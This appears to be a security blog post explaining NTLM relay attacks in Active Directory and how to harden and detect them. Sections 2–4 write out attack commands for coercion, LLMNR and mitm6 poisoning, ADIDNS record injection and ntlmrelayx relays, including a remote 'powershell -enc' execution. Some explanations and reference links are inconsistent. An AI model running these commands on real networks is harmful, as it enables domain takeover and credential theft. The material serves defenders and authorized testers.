---
title: "Advanced AD — Understanding and Defending Against Forced Authentication and Relay"
description: "This post covers the conditions that make NTLM relay work, coercion techniques such as PetitPotam and PrinterBug, LLMNR and mitm6 poisoning, per-target ntlmrelayx flows, and hardening and detection."
tags:
  - ActiveDirectory
  - NTLM
  - Relay
  - Coercion
  - Hardening
  - OSCP
---

> [!warning] Practice only in authorized environments
> Reproduce the techniques below only in **your own lab, GOAD, retired HTB machines, or a red-team scope with explicit written authorization**. Running LLMNR poisoning or `mitm6` on a production domain is **intercepting legitimate client traffic**, and it leads directly to business disruption, personal data leaks, and legal liability. The measures that ntlmrelayx writes to LDAP (RBCD, Shadow Credentials) permanently modify domain objects, so agree on a rollback plan first.

> [!summary] ⏱️ 5-Second Key Summary
> - **One-line analogy**: NTLM relay is not an attack that copies someone else's employee badge. It is **a repeater that, the moment the person next to you puts a finger on the fingerprint scanner, stands behind them and sends the electronic signal back through an intermediate point**. Without signing, channel binding, or EPA, the back door opens as-is.
> - **The conditions are 3 ANDs**: ① **a relayable session** (no SMB signing, no LDAP signing/channel binding, no HTTP EPA) ② **a way to obtain authentication traffic** (coercion, name resolution poisoning, mitm6) ③ **privileges on the relay target** (RBCD, Shadow Credentials, AD CS enrollment, SMB local admin).
> - **Easy to miss**: SMB signing applies only to SMB, and LDAP signing only to LDAP. Even where servers have signing turned on, **many organizations still have client (workstation) defaults off**, and HTTP AD CS Web Enrollment is installed with EPA off by default.
> - **Root measures**: **audit NTLM usage (Event 8001–8004) → enforce signing, CBT, and EPA via GPO → block coercion RPC interfaces and patch → ban NTLM itself on paths where possible**. The links to cut are both the "point where authentication is generated" and the "point where relay is received".

If [[AD Kerberos Chain Attacks - Taking Over the DC via Delegation Abuse and Token Impersonation|AD Kerberos Chain Attacks — Taking Over the DC via Delegation Abuse and Token Impersonation]] and [[Windows AD Penetration - Three Credential Pivoting and Privilege Escalation Techniques|Windows AD Penetration — Three Credential Pivoting and Privilege Escalation Techniques]] were about "how to use the credentials you have secured", this post is about **"how to intercept another account's authentication in the middle without any credentials, and escalate privileges from it"**. For AD's basic structure (SPN, DACL, trusts), see [[AD Architecture Basics Before the Attack Chain - Kerberos, NTLM, DACL-ACE, GPO-SYSVOL and Domain Trusts|AD Architecture Basics Before the Attack Chain — Kerberos, NTLM, DACL/ACE, GPO/SYSVOL, and Domain Trusts]].

All commands in this post are generalized with placeholders (`<domain>`, `<dc>`, `<target>`), and the example domain is `corp.local` with IPs from the private `10.0.0.0/24` range. This PC cannot run an AD lab, so **the tool options and syntax were verified against official READMEs and documentation, but the execution results themselves are unverified**. Reproduce them on the GOAD or retired HTB machines in the "Lab environments" section below.

---

## Forced authentication and relay techniques at a glance

| Technique | Requirements | What you gain | Defense point to cut |
|---|---|---|---|
| **SMB relay → SMB** | Target host's **SMB signing not enforced** + the relayed account is a local admin on the target | Code execution on the target, SAM dump | SMB signing "always require" GPO |
| **SMB/HTTP relay → LDAP(S)** | DC's **LDAP signing/CBT not enforced** + machine account or privileged account authentication | RBCD setup, msDS-KeyCredentialLink write (Shadow Credentials) | LDAP Signing and Channel Binding GPO |
| **HTTP relay → AD CS Web Enrollment (ESC8)** | AD CS Web Enrollment active + EPA not applied | Valid certificate for a machine or user name → possible DC takeover via PKINIT | Remove Web Enrollment or enable EPA |
| **HTTP relay → MSSQL** | Target MSSQL accepts Windows authentication + relayed account privileges | SQL session, xp_cmdshell conditionally | MSSQL-specific Kerberos, EPA, separate SQL logins |
| **MS-EFSR (PetitPotam)** | DC or host exposing EFSRPC + anonymous or authenticated session | NTLM authentication of the target machine account occurs | KB5005413 patch, RPC filter, block NTLM |
| **MS-RPRN (PrinterBug)** | Target's Print Spooler active + domain user authentication | NTLM authentication of the target machine account occurs | Disable Spooler, RPC Filter |
| **MS-DFSNM (DFSCoerce)** | DFSN namespace configured on the target | DC or file server machine account authentication | DFSNM RPC filter, patch |
| **LLMNR/NBT-NS/mDNS** | Same broadcast domain, typo or failed name resolution | Victim's Net-NTLMv2 hash | Turn off LLMNR and NetBIOS via GPO |
| **mitm6 (DHCPv6)** | Same L2, IPv6 not disabled (enabled by default), authentication server exposed | Redirect all Windows traffic to the attacker proxy | RA Guard, DHCPv6 guard, IPv6 policy |
| **ADIDNS record registration** | Domain user + ADIDNS zone protection not configured | Hijack arbitrary host names | Harden ADIDNS ACLs, minimize DnsAdmins |

> [!important] Do not jump to the conclusion "signing is on, so we are safe"
> Even where SMB signing is set to "always require" on servers, **LDAP, HTTP, and RPC are separate channels**. You must check signing/CBT/EPA per path, and the judgment "we cannot get in over SMB, so relay is not possible" can **completely miss the ESC8, LDAPS, and MSSQL paths**.

---

## 1. NTLM and the conditions for relay: why it works

### 1.1 NTLM handshake summary

NTLM is a challenge-response protocol. The password itself is never transmitted, but **the client proves to the server that "it owns that password" by answering the server's challenge with `HMAC-MD5(NT-hash, challenge + AV_PAIRs)`**.

```mermaid
sequenceDiagram
    participant C as Client
    participant S as Server
    C->>S: NEGOTIATE_MESSAGE (supported flags)
    S->>C: CHALLENGE_MESSAGE (server challenge, Target info)
    C->>S: AUTHENTICATE_MESSAGE (username, NTProofStr, AV_PAIRs)
    S-->>C: Authentication success/failure
```

Here, **the server's identity and the challenge are not cryptographically bound together.** If an attacker receives the challenge and response and retransmits them as-is to **a different server**, that server sees it as a normal authentication. This is the root of relay.

### 1.2 What each protocol's "signing" blocks

| Channel | Protection feature | How it works | Default |
|---|---|---|---|
| SMB | SMB Signing | Inserts an HMAC keyed with the session key into each message; verification fails if the session is hijacked mid-stream | DCs "always require"; member servers and workstations usually off |
| LDAP | LDAP Signing | Integrity protection for SASL binds | "Negotiate" by default (unsigned allowed) |
| LDAPS | Channel Binding Token (CBT, EPA) | Includes TLS channel binding in the NTLM AV_PAIRs; mismatch when relayed into a different TLS session | Inactive by default, [ADV190023](https://msrc.microsoft.com/update-guide/vulnerability/ADV190023) recommends it |
| HTTP/HTTPS | Extended Protection for Authentication (EPA) | Includes channel binding + service binding in the NTLM token | Inactive by default in IIS (enable manually per site) |

**The AV_PAIR values `MsvAvChannelBindings` and `MsvAvTargetName`** are the core of CBT and EPA. If an attacker splices in a different TLS session in the middle, these two values do not match and the server rejects the authentication.

### 1.3 Judging whether a session is "relayable"

ntlmrelayx judges relayability by looking at three things.

1. **NEGOTIATE_SIGN / NEGOTIATE_SEAL are not required** → the server does not enforce signing.
2. **TargetInfo does not include channel binding** → EPA/CBT inactive.
3. **The authenticating account has valid privileges on the target**.

Enumeration compresses into these two commands.

```bash
# Survey SMB signing and session encryption status across the board (NetExec)
nxc smb 10.0.0.0/24 --gen-relay-list relay_targets.txt

# Check whether a specific DC requires LDAP signing/CBT
nxc ldap <dc> -u <user> -p '<pw>' -M ldap-checker
```

Hosts that come back as `signing:False` in the `nxc` results are relay receive candidates for SMB. For LDAP, the `ldap-checker` module reports both signing and CBT. (NetExec official documentation: <https://www.netexec.wiki/smb-protocol/misc/generate-relay-list>)

- References: [Microsoft — NTLM authentication (MS-NLMP)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/b38c36ed-2804-4868-a9ff-8dd3182128e4), [ADV190023 — Microsoft guidance for LDAP channel binding](https://msrc.microsoft.com/update-guide/vulnerability/ADV190023), [KB4520412 — EPA support](https://support.microsoft.com/kb/4520412)

---

## 2. Obtaining authentication traffic (A): Coercion

### 2.1 Principle

Many MS-RPC interfaces in Windows have functions that **make a remote host authenticate automatically to a UNC path the target specifies**. The caller can invoke this function anonymously or at **domain user level**, and the victim host then performs NTLM authentication to the UNC server **with its own machine account credentials (`DC01$`, `FS01$`)**. A machine account has the right to write LDAP `msDS-AllowedToActOnBehalfOfOtherIdentity` (RBCD) for itself, so **if you relay that machine account's authentication to LDAP, you can take over that machine by setting RBCD**.

```mermaid
flowchart LR
    A["Attacker 10.0.0.50<br/>ntlmrelayx: receiving on 445"] -->|① EFSRPC call| B["DC 10.0.0.10<br/>EFSRPC service"]
    B -->|② Machine account NTLM auth to UNC| A
    A -->|③ Relay the received auth to LDAPS| C["DC LDAP"]
    C -->|④ RBCD or Shadow Cred write succeeds| D["DC takeover path secured"]
```

### 2.2 Main coercion vectors

| Technique | RPC interface | Required privileges | Tool |
|---|---|---|---|
| **PetitPotam** | MS-EFSR (`\PIPE\lsarpc`, `\PIPE\efsrpc`) `EfsRpcOpenFileRaw` etc. | Anonymous or authenticated user (varies by patch) | `PetitPotam.py`, `coercer coerce` |
| **PrinterBug** | MS-RPRN `RpcRemoteFindFirstPrinterChangeNotificationEx` | Domain user | `SpoolSample.exe`, `rprn.py`, `coercer` |
| **DFSCoerce** | MS-DFSNM `NetrDfsRemoveStdRoot` etc. | Domain user | `dfscoerce.py`, `coercer` |
| **ShadowCoerce** | MS-FSRVP | Domain user | `shadowcoerce.py`, `coercer` |
| **WSPCoerce** | MS-WSP (Windows Search) | Domain user | `coercer` module |

The integrated tool is Coercer. Official repository: <https://github.com/p0dalirius/Coercer>. Coercer has two subcommands: "scan" (enumerate vulnerable methods) and "coerce" (force authentication).

```bash
# Check only which coercion methods are open (less intrusive)
coercer scan -u <user> -p '<pw>' -d <domain> -t <target>

# Make a specific target authenticate to the attacker listener (10.0.0.50)
coercer coerce -u <user> -p '<pw>' -d <domain> -t <target> -l 10.0.0.50
```

See `coercer -h` and the [p0dalirius/Coercer README](https://github.com/p0dalirius/Coercer#readme) for detailed options. **The execution results themselves are unverified**; each tool only handles the MSRPC call flow, and **a separate ntlmrelayx receives the authentication**.

### 2.3 Conditions and patch countermeasures

| Technique | Key patch / disable method |
|---|---|
| PetitPotam | [KB5005413](https://support.microsoft.com/topic/kb5005413) recommendation (block NTLM authentication), additional variants found in follow-up CVEs after 2022 — the most reliable defense is **blocking NTLM authentication to DCs by policy** |
| PrinterBug | Disable the `Print Spooler` service (recommended disabled by default on DCs), restrict `RpcRemoteFindFirstPrinterChangeNotification*` calls with RPC Filter |
| DFSCoerce | Some methods patched after [KB5014677](https://support.microsoft.com/topic/kb5014677), block MS-DFSNM interface UUIDs with RPC Filter |
| ShadowCoerce | Disable FSRVP service, RPC Filter |

For RPC Filter examples, Microsoft's [netsh rpc filter guide](https://learn.microsoft.com/en-us/windows/win32/rpc/registering-authentication-services) and the [Akamai research team's public RPC filter ruleset](https://github.com/akamai/akamai-security-research/tree/main/rpc_toolkit) are useful.

- References: [SpecterOps — Relaying NTLM Authentication From SCCM Clients](https://posts.specterops.io/relaying-ntlm-authentication-from-sccm-clients-7f9ee6b47d0f) (related background), [Coercer README](https://github.com/p0dalirius/Coercer), [PetitPotam original](https://github.com/topotam/PetitPotam), [Microsoft — Print Spooler security](https://learn.microsoft.com/en-us/windows-hardware/drivers/print/introduction-to-print-spooler)

---

## 3. Obtaining authentication traffic (B): Name resolution poisoning

### 3.1 LLMNR / NBT-NS / mDNS

When a DNS lookup fails, Windows sends "who knows this name?" questions over multicast/broadcast in the order **LLMNR (UDP 5355), NBT-NS (UDP 137), mDNS (UDP 5353)**. If an attacker is on the same L2, they answer "me", and the victim believes that response and attempts NTLM authentication. The result is a **Net-NTLMv2 hash**, and because it is the entire response including the server challenge, **both relay and offline cracking are possible**.

```bash
# Responder: poisoning + hash collection (-A is analysis mode, does not actually respond)
responder -I eth0 -A           # First observe what requests are floating around
responder -I eth0              # Actually respond (poisoning)

# When using it only for relay, poisoning is Responder and receiving is ntlmrelayx
# In Responder.conf, set SMB/HTTP = Off and keep only the poisoning service
```

Responder official repository: <https://github.com/lgandx/Responder>. Looking at the environment first with `-A` analysis mode is **a required step to avoid accidentally sending responses on a production network**.

### 3.2 mitm6: becoming the "default IPv6 DNS" via DHCPv6

Modern Windows enables IPv6 by default and prefers it over IPv4. `mitm6` **declares the attacker as the default DNS server with DHCPv6 responses** and takes over all internal organizational queries. It then answers the received queries with itself and passes HTTP/SMB to ntlmrelayx.

```bash
# Take the position of IPv6 DNS — limited to the corp.local domain
mitm6 -d corp.local

# At the same time, ntlmrelayx receives HTTP authentication and relays it to LDAPS
impacket-ntlmrelayx -6 -t ldaps://<dc> -wh fakewpad.corp.local --delegate-access
```

`-wh` is the host name for the WPAD automatic configuration URL, and it induces the **automatic proxy detection path** of browsers and Windows. Official repository: <https://github.com/dirkjanm/mitm6>.

### 3.3 ADIDNS record registration

AD-integrated DNS (ADIDNS) allows by default **domain users to create DNS records for their own names**. If an attacker uploads an A record with a name like `wpad` or `fileserver01`, the entire organization connects to the attacker IP even without Responder.

```bash
# dnstool.py (reimplementation of Kevin Robertson's technique)
dnstool.py -u 'corp.local\<user>' -p '<pw>' -a add -r wpad -d 10.0.0.50 <dc>
```

Tool: <https://github.com/dirkjanm/krbrelayx> (includes dnstool). The defense is shrinking `DnsAdmins` and **revoking the `CreateChild` right on the ADIDNS partition**.

- References: [Microsoft — Disable LLMNR](https://learn.microsoft.com/en-us/troubleshoot/windows-server/networking/disable-llmnr-via-group-policy), [dirkjanm — mitm6](https://blog.fox-it.com/2018/01/11/mitm6-compromising-ipv4-networks-via-ipv6/), [Kevin Robertson — ADIDNS original](https://www.netspi.com/blog/technical/network-penetration-testing/exploiting-adidns/)

---

## 4. ntlmrelayx flows by target

ntlmrelayx is the relay engine included in impacket (official: <https://github.com/fortra/impacket>, file `examples/ntlmrelayx.py`). It supports receiving on SMB 445, HTTP 80, HTTPS 443, WCF, and more. The target (`-t` / `-tf`) is distinguished by scheme.

```bash
impacket-ntlmrelayx -tf relay_targets.txt   # SMB → SMB relay (default)
impacket-ntlmrelayx -t ldaps://<dc> --delegate-access --escalate-user <attacker_user>
impacket-ntlmrelayx -t ldaps://<dc> --shadow-credentials --shadow-target <victim_user>
impacket-ntlmrelayx -t http://<ca>/certsrv/certfnsh.asp --adcs --template Machine
impacket-ntlmrelayx -t mssql://<sqlhost>
```

### 4.1 LDAP(S): RBCD and Shadow Credentials

**The most-used combination** is **machine account Coercion → LDAPS relay**.

- `--delegate-access`: writes to `msDS-AllowedToActOnBehalfOfOtherIdentity` so that an account the attacker controls (e.g., `attacker`) sets up **Resource-Based Constrained Delegation (RBCD)** for the victim machine. Afterwards, secure a TGS with `impacket-getST -spn cifs/<target> -impersonate administrator`.
- `--shadow-credentials`: registers the attacker's public key on the victim user/machine's **`msDS-KeyCredentialLink`**. Afterwards, recover the TGT and NTLM hash via PKINIT (UnPAC-the-hash).

RBCD works **when the victim machine account can write its own attribute**. Machine accounts by default have write access to their own object's `Validated-SPN` and `User-Account-Restrictions`, but `AllowedToActOnBehalfOfOtherIdentity` requires **DC-level write privileges or a specific ACE**. The product of Coercion is machine account authentication, so that machine is "itself", and writing this attribute about itself is almost always allowed — this is the core leverage of the attack.

### 4.2 SMB: when you gain local admin

```bash
impacket-ntlmrelayx -tf relay_targets.txt -c 'powershell -enc <b64>'
# or SAM dump
impacket-ntlmrelayx -tf relay_targets.txt
```

There is real effect only when the relayed account is a **local admin** on the target; otherwise you log in at anonymous level. SMB signing "always require" is the default on DCs, but **be sure to check the signing defaults on file servers and DB servers**.

### 4.3 HTTP → AD CS Web Enrollment (ESC8)

```bash
impacket-ntlmrelayx -t http://<ca>/certsrv/certfnsh.asp --adcs --template Machine
# If you generate DC machine account authentication with PetitPotam
# obtain a valid certificate in the name of DC01$ → PKINIT → TGT → UnPAC-the-hash → DC hash
```

The next post covers ESC8 in more depth, but for this post just remember that **HTTP Web Enrollment (certsrv) accepts NTLM without EPA**. The defense is **removing Web Enrollment** or setting **EPA = Required per IIS site**.

### 4.4 MSSQL

```bash
impacket-ntlmrelayx -t mssql://<sqlhost>
```

When an admin-level relay succeeds, it connects to the `enable_xp_cmdshell` → OS command flow. The defense is **disabling NTLM on SQL Server (allow Kerberos only)**, **TLS + EPA**, and separating the SQL login and domain login layers.

### 4.5 Common errors table

| Symptom | Cause | Response |
|---|---|---|
| `SMB SessionError STATUS_ACCESS_DENIED` | Signing is required, or the relayed account has no privileges | Use `--gen-relay-list` to select hosts with signing off first |
| `LDAP Result: strongerAuthRequired` | DC enforces LDAP Signing | Check that the target is LDAPS (:636) and CBT is not enforced; if it still fails, EPA/CBT is on |
| `KDC_ERR_PADATA_TYPE_NOSUPP` | KDC does not support PKINIT / time skew | Sync DC time, `w32tm`/`ntpdate`, within 2 minutes |
| **The victim's authentication never arrives at ntlmrelayx at all** | The Coercion call is rejected anonymously, or the victim does not route to the attacker IP | Retry Coercer with `-u` authentication, check `ping`/routing, reset the `-wh` WPAD host name |
| `ERROR_INVALID_ADMIN_DOMAIN` (AD CS) | Template name does not match the CA's published templates | Check the official template name with `certipy find`, then specify `--template` |
| `KRB_AP_ERR_MODIFIED` | The NTLM received via relay is detected as tampered in the PKINIT branch | The relay target is wrong, or the TLS server name differs — recheck the SPN/target host |

- References: [impacket ntlmrelayx](https://github.com/fortra/impacket/blob/master/examples/ntlmrelayx.py), [dirkjanm — Shadow Credentials](https://dirkjanm.io/ntlm-relaying-to-ad-certificate-services/), [dirkjanm — krbrelayx (RBCD)](https://dirkjanm.io/krbrelayx-unconstrained-delegation-abuse-toolkit-release/)

---

## 5. Lab environments (public labs)

| Environment | Techniques covered | Official documentation |
|---|---|---|
| [GOAD — "SEVENKINGDOMS" scenario](https://orange-cyberdefense.github.io/GOAD/) | PetitPotam, Shadow Credentials, LLMNR, ntlmrelayx → LDAP | ADCS and Relay chapters of the GOAD README |
| [GOAD-Light](https://github.com/Orange-Cyberdefense/GOAD) | Reduced version, reproduces the basic Coercion+Relay path | Same as above |
| [HTB — Forest (retired)](https://www.hackthebox.com/machines/Forest) | ASREProast + Mimikatz + BloodHound (basics of the related AD chain) | HTB official Writeups (summary versions public) |
| [HTB — Sauna (retired)](https://www.hackthebox.com/machines/Sauna) | ASREProast + WinRM + DCSync | Same as above |
| [HTB — Monteverde (retired)](https://www.hackthebox.com/machines/Monteverde) | Azure AD Connect sync account pivot — reference for the relay front-end flow | Same as above |
| [TryHackMe — Attacking Kerberos](https://tryhackme.com/room/attackingkerberos) | AS-REP/Kerberoast/Delegation basics, the step before Coercion | The room's official description |

Commands and options for environments that cannot be run on this PC were organized based on **each tool repository's README and Microsoft Learn**. Coercion in particular sees frequent patches and variants, so before engaging, **be sure to recheck the latest status of each CVE and KB**.

---

## 6. Hardening: "cut it twice"

The attack breaks if you block only one of the two points: **the point where authentication is created** or **the point where relay is received**. Cutting both is the basis of defense in depth.

### 6.1 Receiving side (relay targets)

| Protection | How to enable it | Scope |
|---|---|---|
| **SMB Signing always require** | GPO: `Computer Configuration → Policies → Windows Settings → Security Settings → Local Policies → Security Options → Microsoft network server: Digitally sign communications (always) = Enabled` | All servers and workstations (default on DCs) |
| **LDAP Signing require** | GPO: `Domain controller: LDAP server signing requirements = Require signing` | All DCs |
| **LDAP Channel Binding require** | GPO: `Domain controller: LDAP server channel binding token requirements = Always` ([ADV190023](https://msrc.microsoft.com/update-guide/vulnerability/ADV190023)) | All DCs |
| **IIS EPA = Required** | Manual setting **per IIS site that accepts NTLM**: AD CS Web Enrollment, Exchange ECP and EWS, etc. | Per site |
| **MSSQL strong authentication** | `Force Encryption = Yes` + Kerberos SPN registration + deny NTLM or TLS+EPA | Each instance |

### 6.2 Sending side (Coercion/Poisoning)

| Protection | Application |
|---|---|
| **LLMNR disabled** | GPO `Turn off multicast name resolution = Enabled` |
| **NBT-NS disabled** | NIC setting "Disable NetBIOS over TCP/IP", a DHCP option, or deploy the registry value `HKLM\SYSTEM\CurrentControlSet\Services\NetBT\Parameters\Interfaces\Tcpip_{GUID}\NetbiosOptions=2`; pre-verify impact on legacy apps |
| **mDNS disabled (Win10 1803+)** | Registry `HKLM\System\CurrentControlSet\Services\Dnscache\Parameters\EnableMDNS=0` |
| **IPv6 RA/DHCPv6 control** | Switch RA Guard, DHCPv6 Guard; complete disablement is not recommended by Microsoft |
| **Print Spooler disabled (servers)** | `Set-Service Spooler -StartupType Disabled; Stop-Service Spooler` (recommended disabled by default on DCs) |
| **RPC Filter** | Block MS-EFSR/MS-RPRN/MS-DFSNM interface UUIDs with `netsh rpc filter` |
| **NTLM audit → block** | GPO `Network security: Restrict NTLM: Outgoing NTLM traffic to remote servers = Audit all` → after log analysis, switch to `Deny all accounts` |
| **AD CS Web Enrollment removed** | If not needed, remove the role service in Server Manager |

### 6.3 ADIDNS

```powershell
# Minimize DnsAdmins membership
Get-ADGroupMember -Identity "DnsAdmins"

# Revoke the CreateChild right on the ADIDNS partition from Authenticated Users
# dsacls "DC=corp,DC=local,CN=MicrosoftDNS,DC=DomainDnsZones,DC=corp,DC=local"
#   /R "NT AUTHORITY\Authenticated Users"
```

This measure **can affect existing legacy record registration flows**, so pre-verify it in a test environment with one Zone before deploying.

- References: [Microsoft — Network security: Restrict NTLM](https://learn.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/network-security-restrict-ntlm-outgoing-ntlm-traffic-to-remote-servers), [Microsoft — EPA guide](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/component-updates/ldap-session-security-settings-and-requirements-after-adv190023), [SpecterOps — Hunting for NTLM Relay](https://posts.specterops.io/hunting-in-active-directory-unconstrained-delegation-forests-trusts-71f2b33688e1)

---

## 7. Detection: event IDs and network signatures

### 7.1 Windows event logs

| Event ID | Source | Meaning | Relay correlation |
|---|---|---|---|
| 4624 | Security | Successful logon | `LogonType=3` (Network), a **surge in `AuthenticationPackageName=NTLM`** is abnormal |
| 4625 | Security | Failed logon | Many accounts failing from the same source IP → poisoning reconnaissance |
| 4648 | Security | Explicit credential use | A machine account attempts to log on to another host |
| 5140 / 5145 | Security | Network share access and detailed access | Machine accounts swarming SYSVOL and C$ are a relay product |
| 4697 | Security | Service installed | The RCE step after relay (e.g., psexec svc) |
| 4698 / 4702 | Security | Scheduled task created or modified | Same as above |
| 8001–8004 | `Microsoft-Windows-NTLM/Operational` | NTLM call auditing (per server/client/domain) | The **only official source** for NTLM usage status |

Turning on the GPO `Network security: Restrict NTLM: Audit ...` fills in 8001–8004. Once audit logs accumulate, you can predict the impact of switching to `Deny` with data.

### 7.2 Network signatures

```zeek
# Zeek: log when the session encryption flag is off in NTLM authentication
# (use the negotiate_flags field of the ntlm.log default log from the zeek-ntlm package)
event ntlm_authenticate(c: connection, request: NTLM::AuthenticateRequest) {
    if ( ! (request$ntlm$negotiate_flags & 0x00000020) )  # NEGOTIATE_SEAL off
        print fmt("NTLM w/o SEAL from %s to %s", c$id$orig_h, c$id$resp_h);
}
```

For Suricata/Snort rules, the fastest way is to take the `PetitPotam`, `PrinterBug`, and `DFSCoerce` related SIDs from the community-distributed `emerging-exploit.rules` (ET OPEN: <https://rules.emergingthreats.net/open/>).

### 7.3 Previewing attack paths with BloodHound

[BloodHound CE](https://support.bloodhoundenterprise.io/hc/en-us/articles/17730587918107) / [Legacy BloodHound](https://github.com/BloodHoundAD/BloodHound) query examples:

```cypher
// RBCD write ACEs obtainable via NTLM relay
MATCH p=(c:Computer)-[:WriteAccountRestrictions|GenericAll|GenericWrite]->(c)
RETURN p LIMIT 25

// Possible Shadow Credentials targets (msDS-KeyCredentialLink write ACEs)
MATCH p=(a)-[:AddKeyCredentialLink|GenericAll|GenericWrite]->(t)
WHERE NOT a = t
RETURN p LIMIT 25
```

Edge names vary slightly by BloodHound version, so use the [official Edge list](https://support.bloodhoundenterprise.io/hc/en-us/articles/17322357790107) as the baseline. It is safer to **first check the edges you actually have** in the dataset you use with **`MATCH ()-[r]-() RETURN DISTINCT type(r)`**.

- References: [Microsoft — NTLM audit events](https://learn.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/network-security-restrict-ntlm-audit-incoming-ntlm-traffic), [Zeek NTLM analyzer](https://docs.zeek.org/en/current/scripts/base/protocols/ntlm/), [SpecterOps — BloodHound Edges](https://support.bloodhoundenterprise.io/hc/en-us/articles/17322357790107)

---

## 8. Attacks that continue to the next stage

- **Escalation to AD CS**: HTTP relay → Web Enrollment (ESC8) is covered together with ESC1–ESC15 in [[Advanced AD - A Complete Guide to AD CS Certificate Attacks|Advanced AD — A Complete Guide to AD CS Certificate Attacks]]. The product of ESC8 is a certificate for PKINIT, and if **UnPAC-the-hash** drops the machine account's NTLM hash from it, it leads directly to DCSync.
- **Kerberos chain**: The RBCD or Shadow Credentials obtained via relay go straight into the **S4U2Self/S4U2Proxy** step of the [[AD Kerberos Chain Attacks - Taking Over the DC via Delegation Abuse and Token Impersonation|Kerberos delegation chain]].
- **Credential pivoting**: If you gain local admin on a host obtained as a relay product, it spreads all the way to Tier-0 credentials via [[Windows AD Penetration - Three Credential Pivoting and Privilege Escalation Techniques|LSASS dumps and token impersonation]].
- **Forest boundary**: If Coercion+LDAPS relay succeeds against a DC in another domain inside the same Forest, it spreads to the entire Forest, exactly as the principle in [[AD Architecture Basics Before the Attack Chain - Kerberos, NTLM, DACL-ACE, GPO-SYSVOL and Domain Trusts|domain trusts]] says: "the security boundary is the Forest".

---

- Source collection: [Microsoft — NTLM authentication](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/b38c36ed-2804-4868-a9ff-8dd3182128e4), [fortra/impacket](https://github.com/fortra/impacket), [p0dalirius/Coercer](https://github.com/p0dalirius/Coercer), [topotam/PetitPotam](https://github.com/topotam/PetitPotam), [dirkjanm/mitm6](https://github.com/dirkjanm/mitm6), [lgandx/Responder](https://github.com/lgandx/Responder), [dirkjanm — NTLM relaying to AD CS](https://dirkjanm.io/ntlm-relaying-to-ad-certificate-services/), [ADV190023](https://msrc.microsoft.com/update-guide/vulnerability/ADV190023), [KB5005413](https://support.microsoft.com/topic/kb5005413), [Orange Cyberdefense GOAD](https://github.com/Orange-Cyberdefense/GOAD), [NetExec Wiki](https://www.netexec.wiki/)